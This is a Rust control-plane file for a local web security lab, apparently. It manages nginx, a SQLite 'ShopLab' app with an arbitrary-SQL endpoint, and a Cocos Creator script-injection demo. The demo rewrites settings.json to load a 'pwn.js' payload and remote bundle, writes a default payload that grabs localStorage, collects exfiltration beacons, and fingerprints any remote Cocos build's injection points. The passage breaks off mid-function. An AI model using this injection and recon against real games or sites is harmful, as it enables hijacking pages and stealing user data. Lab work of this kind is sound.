//! The web application stack: the ShopLab application server (SQLite-backed) and the
//! nginx/OpenResty front door that serves it, controlled over `/api/web/*`.
//!
//! - `GET  /api/web/status`          nginx, lab, gateway, database and service snapshot
//! - `POST /api/web/{start,stop,restart,reload}`  nginx via `roma-web` (config lives there)
//! - `POST /api/web/lab/start`       spawn `html/lab/api/api.py` (python3, 127.0.0.1:9411)
//! - `POST /api/web/lab/stop`        SIGTERM the pid from `run/lab.pid` (or a /proc scan)
//! - `POST /api/web/lab/restart`     stop + start
//! - `POST /api/web/lab/reset`       stop, delete the SQLite file (+ WAL/SHM), start (reseed)
//! - `POST /api/web/lab/sql`         `{ "sql": "...", "params": [...] }` against the lab DB
//! - `GET  /api/web/logs?name=lab&tail=80`
//!
//! The server owns the application server because it owns the data: the lab DB lives in the
//! mcode data dir, and `/api/web/lab/sql` reads/writes exactly the rows the app serves.
//! nginx files stay under `~/.mcode/nginx`; `roma-web` remains the offline CLI.

use crate::json::{self, J};
use rusqlite::types::{Value, ValueRef};
use rusqlite::Connection;
use std::fs::{self, File, OpenOptions};
use std::io::{Read, Write};
use std::net::TcpStream;
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::sync::{Mutex, OnceLock};
use std::time::{Duration, Instant, SystemTime, UNIX_EPOCH};

const LAB_PORT: u16 = 9411;
const WEB_PORTS: [u16; 2] = [8080, 8443];

fn home() -> PathBuf {
    std::env::var_os("HOME")
        .or_else(|| std::env::var_os("USERPROFILE"))
        .map(PathBuf::from)
        .unwrap_or_else(|| PathBuf::from("."))
}

/// `MCODE_WEB_ROOT`, else `~/.mcode/nginx`.
fn root() -> PathBuf {
    std::env::var_os("MCODE_WEB_ROOT")
        .filter(|value| !value.is_empty())
        .map(PathBuf::from)
        .unwrap_or_else(|| home().join(".mcode").join("nginx"))
}

fn run_dir() -> PathBuf {
    root().join("run")
}

fn nginx_pid_file() -> PathBuf {
    run_dir().join("nginx.pid")
}

fn lab_pid_file() -> PathBuf {
    run_dir().join("lab.pid")
}

fn lab_script() -> PathBuf {
    root().join("html").join("lab").join("api").join("api.py")
}

fn logs_dir() -> PathBuf {
    root().join("logs")
}

/// `SPA_LAB_DB`, else `$XDG_DATA_HOME/mcode/web/lab.db`, else `~/.local/share/mcode/web/lab.db`.
pub fn lab_db() -> PathBuf {
    if let Some(path) = std::env::var_os("SPA_LAB_DB").filter(|value| !value.is_empty()) {
        return PathBuf::from(path);
    }
    let data = std::env::var_os("XDG_DATA_HOME")
        .filter(|value| !value.is_empty())
        .map(PathBuf::from)
        .unwrap_or_else(|| home().join(".local").join("share"));
    data.join("mcode").join("web").join("lab.db")
}

fn roma_web() -> PathBuf {
    if let Some(path) = std::env::var_os("ROMA_WEB_BIN").filter(|value| !value.is_empty()) {
        return PathBuf::from(path);
    }
    home().join(".mcode").join("bin").join("roma-web")
}

fn python() -> String {
    std::env::var("PYTHON").unwrap_or_else(|_| "python3".to_string())
}

fn read_pid(path: &Path) -> Option<u32> {
    fs::read_to_string(path).ok()?.trim().parse().ok()
}

#[cfg(target_os = "linux")]
fn pid_alive(pid: u32) -> bool {
    Path::new(&format!("/proc/{pid}")).exists()
}

#[cfg(not(target_os = "linux"))]
fn pid_alive(pid: u32) -> bool {
    Command::new("kill")
        .args(["-0", &pid.to_string()])
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()
        .map(|status| status.success())
        .unwrap_or(false)
}

/// The pid recorded in a pid file, when that process is still alive.
fn live_pid(path: &Path) -> Option<u32> {
    read_pid(path).filter(|pid| pid_alive(*pid))
}

/// The lab process: the pid file first, then a `/proc` scan for the script path.
#[cfg(target_os = "linux")]
fn find_lab_pid() -> Option<u32> {
    if let Some(pid) = live_pid(&lab_pid_file()) {
        return Some(pid);
    }
    let script = lab_script();
    let needle = script.to_string_lossy();
    for entry in fs::read_dir("/proc").ok()?.flatten() {
        let name = entry.file_name();
        let Some(pid) = name.to_str().and_then(|s| s.parse::<u32>().ok()) else {
            continue;
        };
        let Ok(cmdline) = fs::read(format!("/proc/{pid}/cmdline")) else {
            continue;
        };
        if String::from_utf8_lossy(&cmdline).contains(needle.as_ref()) {
            return Some(pid);
        }
    }
    None
}

#[cfg(not(target_os = "linux"))]
fn find_lab_pid() -> Option<u32> {
    live_pid(&lab_pid_file())
}

fn listening(port: u16) -> bool {
    TcpStream::connect_timeout(
        &format!("127.0.0.1:{port}").parse().expect("loopback addr"),
        Duration::from_millis(250),
    )
    .is_ok()
}

/// Minimal HTTP GET: returns `(status, body)` for a loopback request.
fn http_get(port: u16, path: &str) -> Option<(u16, String)> {
    let address = format!("127.0.0.1:{port}");
    let mut stream =
        TcpStream::connect_timeout(&address.parse().ok()?, Duration::from_millis(400)).ok()?;
    stream.set_read_timeout(Some(Duration::from_secs(3))).ok()?;
    stream
        .set_write_timeout(Some(Duration::from_secs(3)))
        .ok()?;
    write!(
        stream,
        "GET {path} HTTP/1.1\r\nHost: 127.0.0.1:{port}\r\nConnection: close\r\nAccept: */*\r\n\r\n"
    )
    .ok()?;
    let mut raw = Vec::new();
    stream.read_to_end(&mut raw).ok()?;
    let text = String::from_utf8_lossy(&raw);
    let status = text
        .split_whitespace()
        .nth(1)
        .and_then(|code| code.parse::<u16>().ok())?;
    let body = text.split_once("\r\n\r\n").map(|(_, b)| b.to_string())?;
    Some((status, body))
}

fn lab_up() -> bool {
    matches!(http_get(LAB_PORT, "/healthz"), Some((200, _)))
}

pub fn lab_counts() -> Option<J> {
    let path = lab_db();
    if !path.is_file() {
        return None;
    }
    let conn = Connection::open_with_flags(
        &path,
        rusqlite::OpenFlags::SQLITE_OPEN_READ_ONLY | rusqlite::OpenFlags::SQLITE_OPEN_NO_MUTEX,
    )
    .ok()?;
    let count = |table: &str| -> Option<f64> {
        conn.query_row(&format!("SELECT count(*) FROM {table}"), [], |row| {
            row.get::<_, i64>(0)
        })
        .ok()
        .map(|n| n as f64)
    };
    Some(json::o(vec![
        ("users", json::n(count("users")?)),
        ("orders", json::n(count("orders")?)),
        ("tokens", json::n(count("tokens")?)),
        ("audit", json::n(count("audit")?)),
    ]))
}

fn tail_lines(path: &Path, want: usize) -> String {
    let Ok(text) = fs::read_to_string(path) else {
        return String::new();
    };
    let lines: Vec<&str> = text.lines().collect();
    let start = lines.len().saturating_sub(want);
    lines[start..].join("\n")
}

fn upstream() -> Option<String> {
    fs::read_to_string(root().join("conf").join("upstream.conf"))
        .ok()?
        .lines()
        .find(|line| line.contains("upstream mcode"))
        .map(|line| line.trim().to_string())
}

fn gateway_ready() -> J {
    let modules = root().join("modules");
    json::o(vec![
        (
            "lua_module",
            json::b(modules.join("ngx_http_lua_module.so").is_file()),
        ),
        (
            "resty_core",
            json::b(root().join("lua").join("resty").join("core.lua").is_file()),
        ),
        (
            "hall_route",
            json::b(
                fs::read_to_string(root().join("conf").join("nginx.conf"))
                    .map(|text| text.contains("location /hall/api/"))
                    .unwrap_or(false),
            ),
        ),
        ("port", json::n(LAB_PORT as f64)),
    ])
}

fn service_state() -> J {
    let path = home()
        .join(".local")
        .join("state")
        .join("mcode")
        .join("service.json");
    match fs::read_to_string(&path)
        .ok()
        .and_then(|text| json::parse(&text).ok())
    {
        Some(doc) => json::o(vec![
            (
                "url",
                doc.get("url").cloned().unwrap_or_else(|| json::s("")),
            ),
            ("pid", doc.get("pid").cloned().unwrap_or(J::Null)),
            ("file", json::s(path.display().to_string())),
        ]),
        None => json::o(vec![("file", json::s(path.display().to_string()))]),
    }
}

// ---------------------------------------------------------------------------
// Cocos Creator web builds (`cocos-lab`)
//
// A Cocos web build is four things: `index.html`, the engine (`cocos-js/cc.js`),
// `src/settings.json`, and asset bundles. The loader trusts `settings.json`:
//   * `jsList` entries are injected as `<script src="src/<entry>">` before the
//     launch scene (`loadJsList` in application.js), and
//   * `server` + `remoteBundles` decide where bundle code is fetched from
//     (`<server>remote/<name>/config.json` then `index.js`, executed as a script).
// Both paths run attacker JavaScript in the game's origin. The control plane
// rewrites `settings.json` to demonstrate that, and inspects remote builds for
// the same surface.
// ---------------------------------------------------------------------------

fn cocos_root() -> PathBuf {
    root().join("html").join("cocos")
}

fn cocos_settings() -> PathBuf {
    cocos_root().join("src").join("settings.json")
}

fn cocos_pristine() -> PathBuf {
    cocos_root().join("src").join("settings.pristine.json")
}

fn cocos_evil() -> PathBuf {
    root().join("html").join("cocos-evil")
}

fn read_json_file(path: &Path) -> Option<J> {
    fs::read_to_string(path)
        .ok()
        .and_then(|text| json::parse(&text).ok())
}

fn jstr(doc: &J, key: &str) -> String {
    doc.get(key)
        .and_then(|value| value.as_str())
        .unwrap_or_default()
        .to_string()
}

fn jlist(doc: &J, key: &str) -> Vec<String> {
    doc.get(key)
        .and_then(|value| value.as_arr())
        .map(|items| {
            items
                .iter()
                .filter_map(|item| item.as_str().map(str::to_string))
                .collect()
        })
        .unwrap_or_default()
}

fn json_list(items: &[String]) -> J {
    J::Arr(items.iter().map(json::s).collect())
}

/// Normalize a target argument into the build's `src/settings.json` URL.
fn settings_url(input: &str) -> String {
    let trimmed = input.trim();
    let mut url = trimmed.split(['?', '#']).next().unwrap_or("").to_string();
    if url.is_empty() {
        return String::new();
    }
    if url.ends_with("settings.json") {
        return url;
    }
    if let Some(stripped) = url.strip_suffix("index.html") {
        url = stripped.to_string();
    }
    format!("{}/src/settings.json", url.trim_end_matches('/'))
}

/// Build root derived from a settings URL (drops `src/settings.json`).
fn build_root(settings_url: &str) -> String {
    settings_url
        .strip_suffix("src/settings.json")
        .unwrap_or(settings_url)
        .trim_end_matches('/')
        .to_string()
}

fn curl_get(url: &str) -> Result<(u16, String), String> {
    let output = Command::new("curl")
        .args([
            "-skS",
            "-L",
            "--max-time",
            "25",
            "-A",
            "mcode-cocos-recon/1",
            "-w",
            "\n%{http_code}",
            url,
        ])
        .output()
        .map_err(|error| format!("curl: {error}"))?;
    if !output.status.success() {
        return Err(String::from_utf8_lossy(&output.stderr).trim().to_string());
    }
    let text = String::from_utf8_lossy(&output.stdout).into_owned();
    let (body, code) = match text.rsplit_once('\n') {
        Some((body, code)) => (body, code),
        None => (text.as_str(), ""),
    };
    let status = code
        .trim()
        .parse::<u16>()
        .map_err(|_| "no HTTP status from curl".to_string())?;
    Ok((status, body.to_string()))
}

fn cocos_summary(doc: &J) -> J {
    json::o(vec![
        ("jsList", json_list(&jlist(doc, "jsList"))),
        ("remoteBundles", json_list(&jlist(doc, "remoteBundles"))),
        ("server", json::s(jstr(doc, "server"))),
    ])
}

/// Live state of the local Cocos build and its injection surface.
pub fn cocos_status() -> J {
    let settings_path = cocos_settings();
    let doc = read_json_file(&settings_path);
    let pristine_exists = cocos_pristine().is_file();
    let injected = match (
        fs::read(&settings_path).ok(),
        fs::read(cocos_pristine()).ok(),
    ) {
        (Some(current), Some(pristine)) => current != pristine,
        _ => false,
    };
    let cc = cocos_root().join("cocos-js").join("cc.js");
    let bundle = cocos_evil().join("remote").join("hotfix");
    let beacons = COCOS_BEACONS
        .get()
        .and_then(|lock| lock.lock().ok())
        .map(|items| items.len())
        .unwrap_or(0);

    json::o(vec![
        (
            "ok",
            json::b(doc.is_some() && cocos_root().join("index.html").is_file()),
        ),
        (
            "build",
            json::o(vec![
                (
                    "engine",
                    json::s(
                        doc.as_ref()
                            .map(|d| jstr(d, "CocosEngine"))
                            .unwrap_or_default(),
                    ),
                ),
                (
                    "platform",
                    json::s(
                        doc.as_ref()
                            .map(|d| jstr(d, "platform"))
                            .unwrap_or_default(),
                    ),
                ),
                (
                    "launch_scene",
                    json::s(
                        doc.as_ref()
                            .map(|d| jstr(d, "launchScene"))
                            .unwrap_or_default(),
                    ),
                ),
                (
                    "debug",
                    doc.as_ref()
                        .and_then(|d| d.get("debug"))
                        .and_then(|v| v.as_bool())
                        .map(json::b)
                        .unwrap_or(J::Null),
                ),
                (
                    "current",
                    doc.as_ref().map(cocos_summary).unwrap_or(J::Null),
                ),
                ("root", json::s(cocos_root().display().to_string())),
                ("settings", json::s(settings_path.display().to_string())),
                ("pristine", json::b(pristine_exists)),
                ("injected", json::b(injected)),
                (
                    "engine_bytes",
                    json::n(
                        fs::metadata(&cc)
                            .map(|meta| meta.len() as f64)
                            .unwrap_or(0.0),
                    ),
                ),
            ]),
        ),
        (
            "evil",
            json::o(vec![
                ("root", json::s(cocos_evil().display().to_string())),
                ("pwn", json::b(cocos_evil().join("pwn.js").is_file())),
                ("bundle", json::b(bundle.join("index.js").is_file())),
            ]),
        ),
        (
            "served",
            json::o(vec![
                ("url", json::s("https://127.0.0.1:8443/cocos/".to_string())),
                ("listening", json::b(listening(8443))),
            ]),
        ),
        ("beacons", json::n(beacons as f64)),
    ])
}

/// Rewrite the local build's `settings.json` to load the lab payload and bundle.
fn cocos_inject(body: &J) -> (u16, J) {
    let settings_path = cocos_settings();
    if !settings_path.is_file() {
        return reply(
            503,
            "cocos.inject",
            &format!("no build at {}", cocos_root().display()),
            false,
        );
    }
    let pristine = cocos_pristine();
    if !pristine.is_file() {
        if let Err(error) = fs::copy(&settings_path, &pristine) {
            return reply(500, "cocos.inject", &format!("pristine: {error}"), false);
        }
    }
    let mut doc = match read_json_file(&settings_path) {
        Some(doc) => doc,
        None => return reply(500, "cocos.inject", "settings.json is not JSON", false),
    };
    let before = cocos_summary(&doc);

    let script = body
        .get("script")
        .and_then(|value| value.as_str())
        .unwrap_or("../../cocos-evil/pwn.js")
        .to_string();
    let server = body
        .get("server")
        .and_then(|value| value.as_str())
        .unwrap_or("/cocos-evil/")
        .to_string();
    let bundle = body
        .get("bundle")
        .and_then(|value| value.as_str())
        .unwrap_or("hotfix")
        .to_string();

    let mut scripts: Vec<J> = doc
        .get("jsList")
        .and_then(|value| value.as_arr())
        .map(|items| items.to_vec())
        .unwrap_or_default();
    if !scripts
        .iter()
        .any(|item| item.as_str() == Some(script.as_str()))
    {
        scripts.push(json::s(&script));
    }
    doc.set("jsList", J::Arr(scripts));

    let mut bundles: Vec<J> = doc
        .get("remoteBundles")
        .and_then(|value| value.as_arr())
        .map(|items| items.to_vec())
        .unwrap_or_default();
    if !bundles
        .iter()
        .any(|item| item.as_str() == Some(bundle.as_str()))
    {
        bundles.push(json::s(&bundle));
    }
    doc.set("remoteBundles", J::Arr(bundles));
    doc.set("server", json::s(&server));

    if let Err(error) = fs::write(&settings_path, json::to_string(&doc)) {
        return reply(500, "cocos.inject", &format!("write: {error}"), false);
    }
    let after = cocos_summary(&doc);
    let bundle_dir = cocos_evil().join("remote").join(&bundle);
    (
        200,
        json::o(vec![
            ("ok", json::b(true)),
            ("action", json::s("cocos.inject")),
            ("message", json::s("settings.json rewritten")),
            ("before", before),
            ("after", after),
            (
                "urls",
                json::o(vec![
                    ("page", json::s("https://127.0.0.1:8443/cocos/")),
                    (
                        "settings",
                        json::s("https://127.0.0.1:8443/cocos/src/settings.json"),
                    ),
                    ("script", json::s("/cocos-evil/pwn.js")),
                    (
                        "bundle_config",
                        json::s(format!("{}/config.json", bundle_dir.display())),
                    ),
                    (
                        "bundle_script",
                        json::s(format!("{}/index.js", bundle_dir.display())),
                    ),
                ]),
            ),
            ("status", cocos_status()),
        ]),
    )
}

fn cocos_reset() -> (u16, J) {
    let settings_path = cocos_settings();
    let pristine = cocos_pristine();
    if !pristine.is_file() {
        return reply(
            409,
            "cocos.reset",
            "no pristine settings.json backup",
            false,
        );
    }
    if let Err(error) = fs::copy(&pristine, &settings_path) {
        return reply(500, "cocos.reset", &format!("restore: {error}"), false);
    }
    (
        200,
        json::o(vec![
            ("ok", json::b(true)),
            ("action", json::s("cocos.reset")),
            ("message", json::s("settings.json restored")),
            ("status", cocos_status()),
        ]),
    )
}

/// Recon a remote Cocos build: parse settings.json and list the injection surface.
fn cocos_inspect(body: &J) -> (u16, J) {
    let target = body
        .get("url")
        .and_then(|value| value.as_str())
        .unwrap_or_default()
        .trim();
    if target.is_empty() {
        return reply(400, "cocos.inspect", "missing url", false);
    }
    let settings = settings_url(target);
    let (status, text) = match curl_get(&settings) {
        Ok(result) => result,
        Err(error) => return reply(502, "cocos.inspect", &format!("{settings}: {error}"), false),
    };
    if status != 200 {
        let sample: String = text.chars().take(200).collect();
        return reply(
            502,
            "cocos.inspect",
            &format!("{settings}: HTTP {status} {sample}"),
            false,
        );
    }
    let doc = match json::parse(&text) {
        Ok(doc) => doc,
        Err(error) => {
            return reply(
                502,
                "cocos.inspect",
                &format!("{settings}: not Cocos settings JSON ({error})"),
                false,
            )
        }
    };
    let engine = jstr(&doc, "CocosEngine");
    let js_list = jlist(&doc, "jsList");
    let remote = jlist(&doc, "remoteBundles");
    let script_packages = jlist(&doc, "scriptPackages");
    let subpackages = jlist(&doc, "subpackages");
    let server = jstr(&doc, "server");

    let mut findings: Vec<J> = Vec::new();
    let mut note = |text: String| findings.push(json::s(text));
    note(format!(
        "settings.json is fetched at runtime over XHR; the loader never verifies it (no SRI, no signature)"
    ));
    if !js_list.is_empty() {
        note(format!(
            "jsList {js_list:?} is injected as <script src=\"src/…\"> before the launch scene — script execution in the game origin"
        ));
    } else {
        note("jsList is empty here, but a writable settings.json can add one; the loader will fetch it".to_string());
    }
    if !remote.is_empty() {
        note(format!(
            "remoteBundles {remote:?} are fetched from `server + \"remote/<name>/index.js\"` and executed as scripts"
        ));
    }
    note(format!(
        "asset server is `{server}`; if that value, the settings file, or the CDN is controllable, bundle code is attacker code"
    ));
    if !script_packages.is_empty() {
        note(format!(
            "scriptPackages {script_packages:?} are imported as top-level module packs (same trust as jsList)"
        ));
    }
    if !subpackages.is_empty() {
        note(format!(
            "subpackages {subpackages:?} are loaded lazily from the asset base"
        ));
    }
    if doc.get("debug").and_then(|value| value.as_bool()) == Some(true) {
        note("debug build: verbose engine logs and readable symbols".to_string());
    }
    note("asset JSON is deserialized by type id (`__type__`); untrusted asset packs are a second code/data path".to_string());

    let root = build_root(&settings);
    let application = curl_get(&format!("{root}/application.js"))
        .map(|(code, body)| {
            json::o(vec![
                ("status", json::n(code as f64)),
                ("bytes", json::n(body.len() as f64)),
                (
                    "loads_js_list",
                    json::b(body.contains("loadJsList") || body.contains("jsList")),
                ),
                (
                    "loads_settings",
                    json::b(body.contains("settings.json") || body.contains("_CCSettings")),
                ),
            ])
        })
        .unwrap_or(J::Null);
    let index = curl_get(&format!("{root}/index.html"))
        .map(|(code, body)| {
            json::o(vec![
                ("status", json::n(code as f64)),
                (
                    "cocos",
                    json::b(body.contains("GameCanvas") || body.contains("Cocos")),
                ),
            ])
        })
        .unwrap_or(J::Null);

    (
        200,
        json::o(vec![
            ("ok", json::b(true)),
            ("action", json::s("cocos.inspect")),
            ("url", json::s(target.to_string())),
            ("settings_url", json::s(settings)),
            ("status", json::n(status as f64)),
            ("engine", json::s(engine)),
            ("platform", json::s(jstr(&doc, "platform"))),
            ("launch_scene", json::s(jstr(&doc, "launchScene"))),
            ("server", json::s(server)),
            ("js_list", json_list(&js_list)),
            ("remote_bundles", json_list(&remote)),
            ("subpackages", json_list(&subpackages)),
            ("script_packages", json_list(&script_packages)),
            ("application", application),
            ("index", index),
            ("findings", J::Arr(findings)),
        ]),
    )
}

/// Write a remote-bundle pair (`config.json` + `index.js`) into the evil asset server.
fn cocos_bundle(body: &J) -> (u16, J) {
    let name: String = body
        .get("name")
        .and_then(|value| value.as_str())
        .unwrap_or("hotfix")
        .chars()
        .filter(|c| c.is_ascii_alphanumeric() || *c == '_' || *c == '-')
        .collect();
    if name.is_empty() {
        return reply(400, "cocos.bundle", "invalid bundle name", false);
    }
    let dir = cocos_evil().join("remote").join(&name);
    if let Err(error) = fs::create_dir_all(&dir) {
        return reply(500, "cocos.bundle", &format!("mkdir: {error}"), false);
    }
    let code = body
        .get("code")
        .and_then(|value| value.as_str())
        .map(str::to_string)
        .unwrap_or_else(|| {
            format!(
                "(function(){{window.__COCOS_BUNDLE__={{marker:'{name}',url:location.href,storage:Object.assign({{}},localStorage)}};document.documentElement.setAttribute('data-cocos-bundle','executed');}})();"
            )
        });
    let config = json::o(vec![
        ("importBase", json::s("import")),
        ("nativeBase", json::s("native")),
        ("name", json::s(&name)),
        ("deps", J::Arr(vec![])),
        ("uuids", J::Arr(vec![])),
        ("paths", json::o(vec![])),
        ("scenes", json::o(vec![])),
        ("packs", json::o(vec![])),
        (
            "versions",
            json::o(vec![("import", J::Arr(vec![])), ("native", J::Arr(vec![]))]),
        ),
        ("redirect", J::Arr(vec![])),
        ("debug", json::b(false)),
        ("extensionMap", json::o(vec![])),
    ]);
    let config_path = dir.join("config.json");
    let script_path = dir.join("index.js");
    if let Err(error) = fs::write(&config_path, json::to_string(&config)) {
        return reply(500, "cocos.bundle", &format!("config: {error}"), false);
    }
    if let Err(error) = fs::write(&script_path, &code) {
        return reply(500, "cocos.bundle", &format!("script: {error}"), false);
    }
    (
        200,
        json::o(vec![
            ("ok", json::b(true)),
            ("action", json::s("cocos.bundle")),
            ("name", json::s(&name)),
            ("config", json::s(config_path.display().to_string())),
            ("script", json::s(script_path.display().to_string())),
            (
                "url",
                json::s(format!("/cocos-evil/remote/{name}/index.js")),
            ),
        ]),
    )
}

static COCOS_BEACONS: OnceLock<Mutex<Vec<J>>> = OnceLock::new();

/// Sink for the lab payload's exfiltration (proves script execution + origin access).
fn cocos_beacon(body: &J) -> (u16, J) {
    let lock = COCOS_BEACONS.get_or_init(|| Mutex::new(Vec::new()));
    let mut items = match lock.lock() {
        Ok(items) => items,
        Err(_) => return reply(500, "cocos.beacon", "beacon lock poisoned", false),
    };
    let entry = json::o(vec![
        ("at", json::n(json::now_ms())),
        ("body", body.clone()),
    ]);
    items.push(entry);
    if items.len() > 20 {
        let drop = items.len() - 20;
        items.drain(0..drop);
    }
    (
        200,
        json::o(vec![
            ("ok", json::b(true)),
            ("action", json::s("cocos.beacon")),
            ("stored", json::n(items.len() as f64)),
        ]),
    )
}

fn cocos_beacons() -> J {
    let items = COCOS_BEACONS
        .get()
        .and_then(|lock| lock.lock().ok())
        .map(|items| items.clone())
        .unwrap_or_default();
    json::o(vec![
        ("ok", json::b(true)),
        ("count", json::n(items.len() as f64)),
        ("beacons", J::Arr(items)),
    ])
}

/// The full stack snapshot.
pub fn status() -> J {
    let nginx_pid = live_pid(&nginx_pid_file());
    let lab_pid = find_lab_pid();
    let up = lab_up();
    let db = lab_db();
    let db_bytes = fs::metadata(&db)
        .map(|meta| meta.len() as f64)
        .unwrap_or(0.0);
    let ports: Vec<J> = WEB_PORTS
        .iter()
        .map(|port| {
            json::o(vec![
                ("port", json::n(*port as f64)),
                ("listening", json::b(listening(*port))),
            ])
        })
        .collect();

    json::o(vec![
        ("ok", json::b(nginx_pid.is_some() && up)),
        (
            "nginx",
            json::o(vec![
                (
                    "pid",
                    nginx_pid.map(|p| json::n(p as f64)).unwrap_or(J::Null),
                ),
                ("up", json::b(nginx_pid.is_some())),
                ("ports", J::Arr(ports)),
                (
                    "upstream",
                    upstream().map(json::s).unwrap_or_else(|| json::s("")),
                ),
                ("root", json::s(root().display().to_string())),
            ]),
        ),
        (
            "lab",
            json::o(vec![
                ("pid", lab_pid.map(|p| json::n(p as f64)).unwrap_or(J::Null)),
                ("up", json::b(up)),
                ("port", json::n(LAB_PORT as f64)),
                ("db", json::s(db.display().to_string())),
                ("db_bytes", json::n(db_bytes)),
                ("counts", lab_counts().unwrap_or_else(|| json::o(vec![]))),
            ]),
        ),
        ("gateway", gateway_ready()),
        ("service", service_state()),
    ])
}

fn run_script(action: &str) -> (bool, String) {
    let path = roma_web();
    if !path.is_file() {
        return (false, format!("missing {}", path.display()));
    }
    match Command::new(&path).arg(action).output() {
        Ok(output) => {
            let mut text = String::from_utf8_lossy(&output.stdout).into_owned();
            let err = String::from_utf8_lossy(&output.stderr);
            if !err.trim().is_empty() {
                if !text.is_empty() {
                    text.push('\n');
                }
                text.push_str(&err);
            }
            (output.status.success(), text.trim().to_string())
        }
        Err(error) => (false, error.to_string()),
    }
}

fn lab_start() -> (u16, J) {
    if lab_up() {
        return reply(200, "lab.start", "already up", true);
    }
    let script = lab_script();
    if !script.is_file() {
        return reply(
            503,
            "lab.start",
            &format!("missing {}", script.display()),
            false,
        );
    }
    let db = lab_db();
    if let Some(parent) = db.parent() {
        let _ = fs::create_dir_all(parent);
    }
    let _ = fs::create_dir_all(logs_dir());
    let log = match OpenOptions::new()
        .create(true)
        .append(true)
        .open(logs_dir().join("lab.log"))
    {
        Ok(file) => file,
        Err(error) => {
            return reply(500, "lab.start", &format!("log: {error}"), false);
        }
    };
    let stderr = match log.try_clone() {
        Ok(file) => file,
        Err(error) => {
            return reply(500, "lab.start", &format!("log clone: {error}"), false);
        }
    };
    let child = Command::new(python())
        .arg(&script)
        .env("SPA_LAB_DB", &db)
        .stdin(Stdio::null())
        .stdout(Stdio::from(log))
        .stderr(Stdio::from(stderr))
        .spawn();
    let child = match child {
        Ok(child) => child,
        Err(error) => {
            return reply(500, "lab.start", &format!("spawn: {error}"), false);
        }
    };
    let pid = child.id();
    let _ = fs::create_dir_all(run_dir());
    let _ = fs::write(lab_pid_file(), pid.to_string());
    let started = Instant::now();
    while started.elapsed() < Duration::from_secs(5) {
        if lab_up() {
            return reply(
                200,
                "lab.start",
                &format!("pid {pid} on 127.0.0.1:{LAB_PORT}"),
                true,
            );
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    let tail = tail_lines(&logs_dir().join("lab.log"), 12);
    reply(
        503,
        "lab.start",
        &format!("pid {pid} did not answer /healthz; log tail:\n{tail}"),
        false,
    )
}

fn lab_stop() -> (u16, J) {
    let pid = find_lab_pid();
    let Some(pid) = pid else {
        let _ = fs::remove_file(lab_pid_file());
        return reply(200, "lab.stop", "not running", true);
    };
    #[cfg(unix)]
    let killed = Command::new("kill")
        .arg(pid.to_string())
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .status()
        .map(|status| status.success())
        .unwrap_or(false);
    #[cfg(not(unix))]
    let killed = false;
    let started = Instant::now();
    while started.elapsed() < Duration::from_secs(5) {
        if !pid_alive(pid) {
            break;
        }
        if !lab_up() {
            break;
        }
        std::thread::sleep(Duration::from_millis(100));
    }
    let _ = fs::remove_file(lab_pid_file());
    if killed || !lab_up() {
        reply(200, "lab.stop", &format!("pid {pid} stopped"), true)
    } else {
        reply(503, "lab.stop", &format!("pid {pid} still alive"), false)
    }
}

fn lab_reset() -> (u16, J) {
    let (stop_code, _) = lab_stop();
    if stop_code != 200 {
        return reply(503, "lab.reset", "lab did not stop", false);
    }
    let db = lab_db();
    for suffix in ["", "-wal", "-shm"] {
        let path = PathBuf::from(format!("{}{suffix}", db.display()));
        if path.exists() {
            if let Err(error) = fs::remove_file(&path) {
                return reply(
                    500,
                    "lab.reset",
                    &format!("remove {}: {error}", path.display()),
                    false,
                );
            }
        }
    }
    lab_start()
}

fn value_to_json(value: ValueRef<'_>) -> J {
    match value {
        ValueRef::Null => J::Null,
        ValueRef::Integer(number) => json::n(number as f64),
        ValueRef::Real(number) => json::n(number),
        ValueRef::Text(text) => J::Str(String::from_utf8_lossy(text).into_owned()),
        ValueRef::Blob(blob) => J::Str(format!("<blob {} bytes>", blob.len())),
    }
}

fn param(value: &J) -> Value {
    match value {
        J::Null => Value::Null,
        J::Bool(flag) => Value::Integer(*flag as i64),
        J::Num(number) if number.fract() == 0.0 && number.abs() < i64::MAX as f64 => {
            Value::Integer(*number as i64)
        }
        J::Num(number) => Value::Real(*number),
        J::Str(text) => Value::Text(text.clone()),
        other => Value::Text(json::to_string(other)),
    }
}

/// Run arbitrary SQL against the lab DB. The lab is a target: write to it.
fn lab_sql(body: &J) -> (u16, J) {
    let sql = body
        .get("sql")
        .and_then(|value| value.as_str())
        .unwrap_or_default()
        .trim();
    if sql.is_empty() {
        return reply(400, "lab.sql", "missing sql", false);
    }
    let params: Vec<Value> = body
        .get("params")
        .and_then(|value| value.as_arr())
        .map(|items| items.iter().map(param).collect())
        .unwrap_or_default();
    let db = lab_db();
    if !db.is_file() {
        return reply(
            404,
            "lab.sql",
            &format!("no database at {}", db.display()),
            false,
        );
    }
    let conn = match Connection::open(&db) {
        Ok(conn) => conn,
        Err(error) => return reply(500, "lab.sql", &error.to_string(), false),
    };
    let mut statement = match conn.prepare(sql) {
        Ok(statement) => statement,
        Err(error) => return reply(400, "lab.sql", &error.to_string(), false),
    };
    let columns: Vec<String> = statement
        .column_names()
        .iter()
        .map(|name| name.to_string())
        .collect();
    if columns.is_empty() {
        let changes = match statement.execute(rusqlite::params_from_iter(params.iter())) {
            Ok(changes) => changes,
            Err(error) => return reply(400, "lab.sql", &error.to_string(), false),
        };
        return (
            200,
            json::o(vec![
                ("ok", json::b(true)),
                ("action", json::s("lab.sql")),
                ("changes", json::n(changes as f64)),
                ("columns", J::Arr(vec![])),
                ("rows", J::Arr(vec![])),
            ]),
        );
    }
    let mut rows = Vec::new();
    let mut query = match statement.query(rusqlite::params_from_iter(params.iter())) {
        Ok(query) => query,
        Err(error) => return reply(400, "lab.sql", &error.to_string(), false),
    };
    loop {
        match query.next() {
            Ok(Some(row)) => {
                let mut cells = Vec::new();
                for index in 0..columns.len() {
                    match row.get_ref(index) {
                        Ok(value) => cells.push(value_to_json(value)),
                        Err(error) => {
                            return reply(500, "lab.sql", &error.to_string(), false);
                        }
                    }
                }
                rows.push(J::Arr(cells));
            }
            Ok(None) => break,
            Err(error) => return reply(400, "lab.sql", &error.to_string(), false),
        }
    }
    (
        200,
        json::o(vec![
            ("ok", json::b(true)),
            ("action", json::s("lab.sql")),
            (
                "columns",
                J::Arr(columns.into_iter().map(json::s).collect()),
            ),
            ("rows", J::Arr(rows)),
        ]),
    )
}

fn reply(code: u16, action: &str, message: &str, ok: bool) -> (u16, J) {
    (
        code,
        json::o(vec![
